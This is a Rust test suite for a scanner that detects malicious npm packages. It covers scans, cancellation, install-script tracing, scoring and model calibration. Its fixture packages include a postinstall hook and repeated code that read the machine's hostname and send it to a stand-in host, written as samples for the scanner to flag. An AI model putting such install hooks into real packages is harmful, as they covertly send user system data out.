use packguard_core::engine::{Engine, EngineConfig, EngineEvent, ScanRequest, Target};
use packguard_core::options::{
    CalibrateOptions, LightOptions, LightView, Mode, ScanOptions, Value,
};
use packguard_core::references::{ReferenceSet, Resolved};
use packguard_core::report::{PackageResult, Verdict};
use packguard_core::tools::{self, ToolEvent, Training};
use std::path::{Path, PathBuf};
use std::sync::mpsc::{self, Receiver};
use std::time::{Duration, Instant};

/// The repository, from `PACKGUARD_REPO` or relative to this crate.
fn repo() -> PathBuf {
    std::env::var_os("PACKGUARD_REPO")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../.."))
}

/// The scanner to test against.
fn scanner() -> PathBuf {
    let exe = std::env::var_os("PACKGUARD_EXE")
        .map(PathBuf::from)
        .unwrap_or_else(|| repo().join("build/packguard.exe"));
    assert!(
        exe.is_file(),
        "packguard.exe is missing at {}",
        exe.display()
    );
    exe
}

/// An empty folder for one test.
fn scratch(name: &str) -> PathBuf {
    let dir = Path::new(env!("CARGO_TARGET_TMPDIR")).join(name);
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

/// Writes one small harmless package.
fn package(dir: &Path, name: &str, code: &str) {
    std::fs::create_dir_all(dir).unwrap();
    let manifest = format!(r#"{{"name":"{name}","version":"1.0.0"}}"#);
    std::fs::write(dir.join("package.json"), manifest).unwrap();
    std::fs::write(dir.join("index.js"), code).unwrap();
}

/// Harmless code that reads the host and calls home, which the install-script rule flags.
fn flagged_package(dir: &Path) {
    std::fs::create_dir_all(dir).unwrap();
    let manifest = r#"{"name":"phones-home","version":"1.0.0","scripts":{"postinstall":
        "node -e \"require('https').get('https://example.invalid/?h='+require('os').hostname())\""}}"#;
    std::fs::write(dir.join("package.json"), manifest).unwrap();
}

/// The verdict on a package that Stage 1 did not flag and Stage 2 did not check for this reason.
fn not_flagged(reason: &str) -> Verdict {
    Verdict::NotFlagged(Some(reason.into()))
}

/// Checks that Stage 2 read a package and that the verdict is what both stages said together.
fn joins_both_answers(result: &PackageResult) {
    let answer = result.stage2.as_ref().expect("Stage 2 reads every package");
    let stage1 = matches!(
        result.verdict,
        Verdict::Malicious | Verdict::FlaggedByStage1
    );
    assert_eq!(result.verdict, Verdict::of_both(stage1, answer.flagged, 0));
}

/// Settings for an engine whose references are one benign zip used as if it were malware.
fn setup(data: &Path) -> (Engine, Receiver<EngineEvent>, ScanRequest) {
    let (engine, events) = Engine::start(EngineConfig {
        scanner_exe: scanner(),
        data_dir: data.to_path_buf(),
        reference_folders: Vec::new(),
        keep_history: true,
    });
    let request = ScanRequest {
        targets: Vec::new(),
        options: ScanOptions::default(),
        references: ReferenceSet::Custom {
            malware: vec![repo().join("data/from-instance/benign/benign_9.zip")],
            benign: Vec::new(),
            password: None,
        },
        stage2: false,
    };
    (engine, events, request)
}

/// Collects a scan's verdicts until it ends; the flag says it ended by `Finished`.
fn results(events: &Receiver<EngineEvent>, scan: u64) -> (Vec<PackageResult>, bool) {
    let mut results = Vec::new();
    loop {
        let event = events
            .recv_timeout(Duration::from_secs(120))
            .expect("the engine went quiet");
        match event {
            EngineEvent::Verdict { scan: of, result } if of == scan => results.push(*result),
            EngineEvent::Finished { scan: of, record } if of == scan => {
                assert_eq!(record.packages.len(), results.len());
                return (results, true);
            }
            EngineEvent::Cancelled { scan: of } if of == scan => return (results, false),
            EngineEvent::Error { message, .. } => panic!("{message}"),
            _ => {}
        }
    }
}

#[test]
fn a_project_is_scanned_kept_loaded_and_cancelled() {
    let data = scratch("engine_scan");
    let project = data.join("project");
    let modules = project.join("node_modules");
    package(&modules.join("plain"), "plain", "module.exports = 1;\n");
    flagged_package(&modules.join("phones-home"));
    for i in 0..60 {
        let code = format!("module.exports = {i};\n");
        package(&modules.join(format!("p{i}")), &format!("p{i}"), &code);
    }
    let (engine, events, mut request) = setup(&data);
    request.options.set("--grammar", Value::Switch(false));
    request.options.set("--script-model", Value::Switch(false));
    request.options.set("--fixed-names", Value::Switch(false));
    request.options.set("--word-points", Value::Switch(false));
    request.targets = vec![Target::Path(project.clone())];
    let scan = engine.scan(request.clone());
    let (found, finished) = results(&events, scan);
    assert!(finished);
    assert_eq!(found.len(), 62);
    let by_name = |name: &str| found.iter().find(|r| r.name == name).unwrap();
    let quiet = not_flagged("Stage 2 is switched off");
    assert_eq!(by_name("plain").verdict, quiet);
    assert_eq!(
        by_name("phones-home").verdict,
        Verdict::FlaggedStage2DidNotRun("Stage 2 is switched off".into())
    );
    assert!(by_name("phones-home").install_rule);
    assert!(!by_name("phones-home").rule_hits.is_empty());
    let counted = by_name("plain").count_model.as_ref().unwrap();
    assert!(!counted.flagged && counted.score < counted.threshold);
    assert_eq!(by_name("phones-home").count_model, None);

    let tables = data.join("tables");
    let lookups: String = (0..400)
        .map(|i| format!("var a{i} = t({i}) + t({}) + t({});\n", i + 1, i + 2))
        .collect();
    package(&tables, "tables", &lookups);
    for (on, verdict) in [
        (
            true,
            Verdict::FlaggedStage2DidNotRun("Stage 2 is switched off".into()),
        ),
        (false, quiet.clone()),
    ] {
        let mut own = request.clone();
        own.options.count_model = on;
        own.targets = vec![Target::Path(tables.clone())];
        let scan = engine.scan(own);
        let (found, _) = results(&events, scan);
        assert_eq!(found[0].verdict, verdict);
        let answer = found[0].count_model.as_ref();
        assert_eq!(
            answer.is_some_and(|a| a.flagged && a.file == "index.js"),
            on
        );
        assert_eq!(answer.is_some(), on);
    }
    for grammar in [true, false] {
        let mut own = request.clone();
        own.options.set("--grammar", Value::Switch(grammar));
        own.targets = vec![Target::Path(tables.clone())];
        let scan = engine.scan(own);
        let (found, _) = results(&events, scan);
        let answer = found[0].count_model.as_ref().unwrap();
        assert!(answer.shapes.len() <= 5);
        assert!(grammar && answer.flagged || answer.shapes.is_empty());
        for shape in &answer.shapes {
            assert!(!shape.shape.is_empty() && shape.times > 0, "{shape:?}");
        }
        assert!(answer.shapes.is_sorted_by(|a, b| a.bits >= b.bits));
    }
    engine.prepare(request.options.clone(), request.references.clone(), false);
    ready(&events);

    let start = Instant::now();
    let accented = data.join("prüfung é 包");
    package(&accented, "accented", "module.exports = 2;\n");
    request.targets = vec![Target::Path(accented)];
    let scan = engine.scan(request.clone());
    let (found, _) = results(&events, scan);
    assert_eq!(found[0].verdict, quiet, "{:?}", found[0]);
    assert!(
        start.elapsed() < Duration::from_secs(1),
        "the second scan took {:?}",
        start.elapsed()
    );

    request.targets = vec![Target::Path(project)];
    let cancelled = engine.scan(request.clone());
    let start = Instant::now();
    engine.cancel();
    assert!(!results(&events, cancelled).1);
    assert!(start.elapsed() < Duration::from_secs(1));
    request.targets = vec![Target::Path(modules.join("plain"))];
    let scan = engine.scan(request.clone());
    let (after, finished) = results(&events, scan);
    assert!(finished && after.len() == 1 && after[0].name == "plain");

    request.stage2 = true;
    request.targets = vec![Target::Path(modules.join("phones-home"))];
    let scan = engine.scan(request.clone());
    let (found, _) = results(&events, scan);
    assert_eq!(
        found[0].verdict,
        Verdict::FlaggedStage2DidNotRun("Stage 2 is not set up.".into())
    );
    assert_eq!(
        packguard_core::history::list(&data).len(),
        8,
        "cancelled scans are not kept"
    );
}

#[test]
fn both_install_script_switches_reach_the_scanner_and_their_answers_come_back() {
    let data = scratch("engine_install_scripts");
    let (engine, events, mut request) = setup(&data);
    let dir = data.join("starter");
    std::fs::create_dir_all(dir.join("lib")).unwrap();
    let manifest = r#"{"name":"starter","version":"1.0.0","scripts":{"preinstall":"echo hello",
        "install":"python setup.py","postinstall":"node setup.dat"}}"#;
    std::fs::write(dir.join("package.json"), manifest).unwrap();
    std::fs::write(dir.join("setup.py"), "print(1)\n").unwrap();
    std::fs::write(dir.join("setup.dat"), "require('./lib/area');\n").unwrap();
    let code = "module.exports = function area(w, h) { return w * h; };\n";
    std::fs::write(dir.join("lib/area.js"), code).unwrap();
    request.targets = vec![Target::Path(dir)];
    for (trace, model) in [(false, false), (true, false), (false, true), (true, true)] {
        let mut own = request.clone();
        own.options.set("--trace", Value::Switch(trace));
        own.options.set("--script-model", Value::Switch(model));
        let scan = engine.scan(own);
        let (found, _) = results(&events, scan);
        let result = &found[0];
        let quiet = not_flagged("Stage 2 is switched off");
        assert_eq!(result.verdict, quiet, "{trace} {model}");
        assert_eq!(result.install_trace.is_some(), trace);
        assert_eq!(result.script_model.is_some(), model);
        if let Some(found) = &result.install_trace {
            let names: Vec<&str> = found.items.iter().map(|i| i.name.as_str()).collect();
            assert_eq!(names, ["setup.py", "setup.dat", "lib/area.js"]);
            assert!(!found.flagged && !found.items[0].reason.is_empty());
        }
        if let Some(answer) = &result.script_model {
            assert!(!answer.flagged && !answer.keywords);
            assert!(answer.score.is_some_and(|score| score < answer.threshold));
        }
    }
}

#[test]
fn fixed_names_and_word_points_reach_the_scanner_and_the_words_come_back() {
    let data = scratch("engine_words");
    let (engine, events, mut request) = setup(&data);
    let shell = data.join("shell");
    let code = "const dns = require('dns');\nrequire('os').userInfo();\n";
    package(&shell, "shell", code);
    let empty = data.join("empty");
    std::fs::create_dir_all(&empty).unwrap();
    let manifest = r#"{"name":"empty","version":"1.0.0","scripts":{"test":"echo"}}"#;
    std::fs::write(empty.join("package.json"), manifest).unwrap();
    for (names, words) in [(false, false), (true, false), (false, true), (true, true)] {
        let mut own = request.clone();
        own.options.set("--fixed-names", Value::Switch(names));
        own.options.set("--word-points", Value::Switch(words));
        own.targets = vec![Target::Path(shell.clone())];
        let scan = engine.scan(own);
        let (found, _) = results(&events, scan);
        let answer = found[0].word_points.as_ref();
        assert_eq!(answer.is_some(), words, "{names} {words}");
        let Some(answer) = answer else { continue };
        let score = answer.score.unwrap();
        assert_eq!(answer.flagged, score > answer.threshold);
        assert_eq!(answer.total, answer.words.len() as u64);
        assert!(answer.words.is_sorted_by(|a, b| a.points >= b.points));
        let module = answer.words.iter().find(|w| w.word == "dns");
        assert_eq!(module.unwrap().kind, "module");
    }
    request.options.set("--word-points", Value::Switch(true));
    request.targets = vec![Target::Path(empty)];
    let scan = engine.scan(request);
    let (found, _) = results(&events, scan);
    let answer = found[0].word_points.as_ref().unwrap();
    assert!(answer.score.is_none() && !answer.flagged && answer.words.is_empty());
}

#[test]
#[ignore = "model: needs PACKGUARD_DATA with Stage 2 set up by the setup test"]
fn model_engine_gets_stage2_answers() {
    let data = std::env::var_os("PACKGUARD_DATA").expect("set PACKGUARD_DATA to the set-up folder");
    let data = PathBuf::from(data);
    let (engine, events) = Engine::start(EngineConfig {
        scanner_exe: scanner(),
        data_dir: data,
        reference_folders: Vec::new(),
        keep_history: false,
    });
    let project = scratch("engine_stage2").join("node_modules");
    for i in 0..3 {
        flagged_package(&project.join(format!("phones-home-{i}")));
    }
    let request = ScanRequest {
        targets: vec![Target::Path(project)],
        options: ScanOptions::default(),
        references: ReferenceSet::Custom {
            malware: vec![repo().join("data/from-instance/benign/benign_9.zip")],
            benign: Vec::new(),
            password: None,
        },
        stage2: true,
    };
    let scan = engine.scan(request);
    let (found, finished) = results(&events, scan);
    assert!(finished && found.len() == 3);
    for result in found {
        println!("{:?} {:?}", result.verdict, result.stage2);
        joins_both_answers(&result);
    }
}

#[test]
#[ignore = "model: needs PACKGUARD_DATA with Stage 2 set up by the setup test"]
fn model_light_mode_gets_stage2_answers() {
    let data = std::env::var_os("PACKGUARD_DATA").expect("set PACKGUARD_DATA to the set-up folder");
    let data = PathBuf::from(data);
    let lab = repo().join("docs/stage1-guide/lab");
    let model = scratch("engine_light_stage2").join("lab.model");
    let packages = Resolved {
        malware: vec![lab.join("refs")],
        benign: vec![lab.join("benign")],
        password: None,
    };
    let (send, built) = mpsc::channel();
    let _task = tools::build_model(
        &scanner(),
        &LightOptions::default(),
        &Training::Both,
        &packages,
        &model,
        send,
    );
    assert!(built.iter().any(|e| matches!(e, ToolEvent::Built { .. })));
    let [malware, harmless] = &Training::Both.written(&model)[..] else {
        panic!("two files");
    };
    let (engine, events) = Engine::start(EngineConfig {
        scanner_exe: scanner(),
        data_dir: data,
        reference_folders: Vec::new(),
        keep_history: false,
    });
    let mut options = ScanOptions::default();
    options.set_mode(Mode::Light);
    options.malware_model = Some(malware.clone());
    options.harmless_model = Some(harmless.clone());
    let scan = engine.scan(ScanRequest {
        targets: vec![Target::Path(lab.join("targets"))],
        options,
        references: ReferenceSet::default(),
        stage2: true,
    });
    let (found, finished) = results(&events, scan);
    assert!(finished && found.len() == 11);
    for result in found {
        println!(
            "{} {:?} {:?}",
            result.path.display(),
            result.verdict,
            result.stage2
        );
        assert!(result.chunks.is_empty() && result.model.is_some());
        joins_both_answers(&result);
    }
}

#[test]
fn a_reference_package_is_flagged_and_its_chunks_are_capped() {
    let data = scratch("engine_chunks");
    let (engine, events, mut request) = setup(&data);
    let package_dir = data.join("big");
    std::fs::create_dir_all(&package_dir).unwrap();
    let manifest = r#"{"name":"calls-out","version":"1.0.0"}"#;
    std::fs::write(package_dir.join("package.json"), manifest).unwrap();
    let code =
        "const h=require('os').hostname();require('https').get('https://example.invalid/'+h);\n";
    for i in 0..30 {
        std::fs::write(package_dir.join(format!("f{i}.js")), code.repeat(400)).unwrap();
    }
    request.options.set_mode(packguard_core::options::Mode::New);
    request.options.threshold = 2.0;
    request.targets = vec![Target::Path(package_dir)];
    let scan = engine.scan(request);
    let (found, _) = results(&events, scan);
    let result = &found[0];
    assert!(result.flagged_chunks > 20);
    assert_eq!(result.chunks.len(), 20);
    assert!(result.chunks.iter().all(|c| c.text.len() <= 16 * 1024));
    assert!(result.chunks.iter().any(|c| !c.text.is_empty()));
    assert!(
        result
            .closest
            .as_ref()
            .is_some_and(|c| !c.package.is_empty())
    );
}

/// The next `Ready` of the engine, as its numbers.
fn ready(events: &Receiver<EngineEvent>) -> (f64, u64, u64) {
    loop {
        let event = events
            .recv_timeout(Duration::from_secs(60))
            .expect("the engine never said it is ready");
        if let EngineEvent::Ready {
            seconds,
            malware_packages,
            benign_packages,
        } = event
        {
            return (seconds, malware_packages, benign_packages);
        }
    }
}

#[test]
fn preparing_again_says_ready_again_and_a_scan_says_what_it_scans_with() {
    let data = scratch("engine_prepare");
    let (engine, events, mut request) = setup(&data);
    let prepare = || engine.prepare(request.options.clone(), request.references.clone(), false);
    prepare();
    let first = ready(&events);
    prepare();
    assert_eq!(ready(&events), first);
    package(&data.join("p"), "claimed", "module.exports = 1;\n");
    request.targets = vec![Target::Path(data.join("p"))];
    let scan = engine.scan(request);
    let mut meta = None;
    loop {
        match events.recv_timeout(Duration::from_secs(60)).unwrap() {
            EngineEvent::Started { scan: of, meta: m } if of == scan => meta = Some(m),
            EngineEvent::PackageFound { name, claims, .. } => {
                assert!(meta.is_some(), "Started comes first");
                assert_eq!((name.as_str(), claims.as_deref()), ("p", Some("claimed")));
            }
            EngineEvent::Finished { scan: of, record } if of == scan => {
                let meta = meta.unwrap();
                assert_eq!(
                    (meta.date, meta.options, meta.references),
                    (
                        record.meta.date,
                        record.meta.options.clone(),
                        record.meta.references.clone()
                    )
                );
                assert_eq!(record.packages[0].claims.as_deref(), Some("claimed"));
                return;
            }
            _ => {}
        }
    }
}

#[test]
fn a_bad_reference_and_a_bad_option_give_readable_errors() {
    let data = scratch("engine_errors");
    let (engine, events, mut request) = setup(&data);
    let broken = data.join("broken.zip");
    std::fs::write(&broken, "not a zip").unwrap();
    package(&data.join("p"), "p", "module.exports = 1;\n");
    request.targets = vec![Target::Path(data.join("p"))];
    request.references = ReferenceSet::Custom {
        malware: vec![broken],
        benign: Vec::new(),
        password: None,
    };
    let scan = engine.scan(request);
    let mut error = String::new();
    loop {
        match events.recv_timeout(Duration::from_secs(60)).unwrap() {
            EngineEvent::Error { message, .. } => error = message,
            EngineEvent::Verdict { result, .. } => {
                assert!(matches!(result.verdict, Verdict::Failed(_)));
            }
            EngineEvent::Finished { scan: of, .. } if of == scan => break,
            _ => {}
        }
    }
    assert!(error.contains("not a zip file"), "{error}");
}

#[test]
fn a_model_is_built_from_the_lab_packages_and_scans_them_without_references() {
    let data = scratch("engine_light");
    let lab = repo().join("docs/stage1-guide/lab");
    let model = data.join("lab.model");
    let packages = Resolved {
        malware: vec![lab.join("refs")],
        benign: vec![lab.join("benign")],
        password: None,
    };
    let [malware, harmless] = &Training::Both.written(&model)[..] else {
        panic!("two files");
    };
    let limits = Training::Limits {
        malware: malware.clone(),
        harmless: harmless.clone(),
    };
    let build = |options: &LightOptions, training: &Training, out: &Path| {
        let (send, events) = mpsc::channel();
        let _task =
            tools::build_model(&scanner(), options, training, &packages, out, send).unwrap();
        let (mut done, mut lines) = (None, 0);
        for event in events {
            match event {
                ToolEvent::Progress(_) => lines += 1,
                ToolEvent::Built { file, text } => done = Some((file, text, lines)),
                ToolEvent::Failed(message) => return Err(message),
                other => panic!("{other:?}"),
            }
        }
        done.ok_or_else(|| "no result".to_string())
    };
    let bad = LightOptions {
        order: Some(99),
        ..Default::default()
    };
    let message = build(&bad, &Training::Both, &model).unwrap_err();
    assert!(message.contains("--order needs"), "{message}");

    let (engine, events, mut request) = setup(&data);
    request.references = ReferenceSet::Custom {
        malware: Vec::new(),
        benign: Vec::new(),
        password: None,
    };
    request.stage2 = true;
    request.options.set_mode(Mode::Light);
    request.options.malware_model = Some(malware.clone());
    request.options.harmless_model = Some(harmless.clone());
    request.targets = vec![Target::Path(lab.join("targets"))];
    let mut checksums = Vec::new();
    for view in [LightView::Ast, LightView::Raw, LightView::Normalised] {
        let options = LightOptions {
            view,
            ..Default::default()
        };
        let (file, text, lines) = build(&options, &Training::Both, &model).unwrap();
        assert!(file == *malware && file.is_file() && harmless.is_file() && lines > 2);
        assert!(text.contains("malware: 3 of 3 packages"), "{text}");
        assert!(text.contains("limits for 2%"), "{text}");
        assert!(!text.contains("packguard:") && !text.contains("written in"));
        let scan = engine.scan(request.clone());
        let (found, finished) = results(&events, scan);
        assert!(finished && found.len() == 11);
        let by_name = |name: &str| {
            let is_wanted = |r: &&PackageResult| r.path.ends_with(format!("{name}@1.0.0"));
            found.iter().find(is_wanted).unwrap()
        };
        let copy = by_name("copy");
        assert_eq!(
            copy.verdict,
            Verdict::FlaggedStage2DidNotRun("Stage 2 is not set up.".into())
        );
        assert!(copy.score.is_none() && copy.chunks.is_empty() && copy.stage2.is_none());
        assert!(copy.count_model.as_ref().is_some_and(|a| a.flagged));
        let harmless = by_name("unrelated");
        assert_eq!(harmless.verdict, not_flagged("Stage 2 is not set up."));
        assert_eq!(harmless.model, copy.model);
        checksums.push(copy.model.clone().unwrap());
    }
    assert!(
        checksums
            .iter()
            .all(|sum| sum.len() == 33 && &sum[16..17] == "+")
    );
    checksums.sort();
    checksums.dedup();
    assert_eq!(checksums.len(), 3, "a rebuilt model is read again");

    let options = LightOptions::default();
    let scan_said = |options_of_scan: &ScanRequest| {
        let scan = engine.scan(options_of_scan.clone());
        let (mut warnings, mut errors, mut judged) = (Vec::new(), Vec::new(), 0);
        loop {
            match events.recv_timeout(Duration::from_secs(60)).unwrap() {
                EngineEvent::Warning(text) => warnings.push(text),
                EngineEvent::Error { message, .. } => errors.push(message),
                EngineEvent::Verdict { result, .. } => {
                    judged += usize::from(!matches!(result.verdict, Verdict::Failed(_)));
                }
                EngineEvent::Finished { scan: of, .. } if of == scan => {
                    return (warnings.join("\n"), errors.join("\n"), judged);
                }
                _ => {}
            }
        }
    };
    build(&options, &Training::Both, &model).unwrap();
    build(&options, &Training::Malware, malware).unwrap();
    let (_, errors, judged) = scan_said(&request);
    assert!(
        judged == 0 && errors.contains("has no limits yet"),
        "{errors}"
    );
    assert!(errors.contains("Measure limits."), "{errors}");

    let (_, text, _) = build(&options, &limits, Path::new("")).unwrap();
    assert!(text.contains("3 of 3 packages measured"), "{text}");
    let (warnings, errors, judged) = scan_said(&request);
    assert!(judged == 11 && errors.is_empty(), "{warnings} {errors}");
    assert!(!warnings.contains("another harmless file"), "{warnings}");

    let other = LightOptions {
        least_count: 2,
        ..Default::default()
    };
    build(&other, &Training::Harmless, harmless).unwrap();
    for _ in 0..2 {
        let (warnings, errors, judged) = scan_said(&request);
        assert!(judged == 11 && errors.is_empty(), "{errors}");
        assert!(warnings.contains("another harmless file"), "{warnings}");
    }

    request.options.harmless_model = Some(malware.clone());
    let (_, errors, judged) = scan_said(&request);
    assert!(
        judged == 0 && errors.contains("both malware files"),
        "{errors}"
    );
}

#[test]
fn clean_and_calibrate_report_their_results() {
    let data = scratch("tools");
    let file = data.join("a.js");
    std::fs::write(&file, "var a = 'he' + 'llo';\n").unwrap();
    let (send, events) = mpsc::channel();
    let _task = tools::clean(&scanner(), &file, send);
    let mut cleaned = false;
    for event in events {
        if let ToolEvent::Cleaned { code, summary } = event {
            assert!(code.contains("hello"), "{code}");
            assert!(summary.starts_with("packguard:"), "{summary}");
            cleaned = true;
        }
    }
    assert!(cleaned);

    let refs = data.join("refs");
    for i in 0..3 {
        let code = format!("function f{i}(x) {{ return x * {i} + 1; }}\n").repeat(20);
        package(&refs.join(format!("r{i}@1.0.0")), "r", &code);
    }
    let references = packguard_core::references::Resolved {
        malware: Vec::new(),
        benign: Vec::new(),
        password: None,
    };
    let (send, events) = mpsc::channel();
    let _task = tools::calibrate(
        &scanner(),
        &CalibrateOptions::default(),
        &references,
        &data.join("calibration.json"),
        send,
    );
    let failed = events.iter().any(|e| matches!(e, ToolEvent::Failed(_)));
    assert!(failed, "calibrate without references has to fail");

    let references = packguard_core::references::Resolved {
        malware: vec![repo().join("data/from-instance/benign/benign_9.zip")],
        benign: vec![repo().join("data/from-instance/benign/benign_a.zip")],
        password: Some("infected".into()),
    };
    let options = CalibrateOptions {
        sample: 2,
        ..Default::default()
    };
    let out = data.join("calibration.json");
    let (send, events) = mpsc::channel();
    let _task = tools::calibrate(&scanner(), &options, &references, &out, send);
    let mut lines = 0;
    let mut done = false;
    for event in events {
        match event {
            ToolEvent::Progress(_) => lines += 1,
            ToolEvent::Calibrated { file, text } => {
                assert!(file.is_file() && !text.is_empty());
                done = true;
            }
            other => panic!("{other:?}"),
        }
    }
    assert!(done && lines > 0);
}
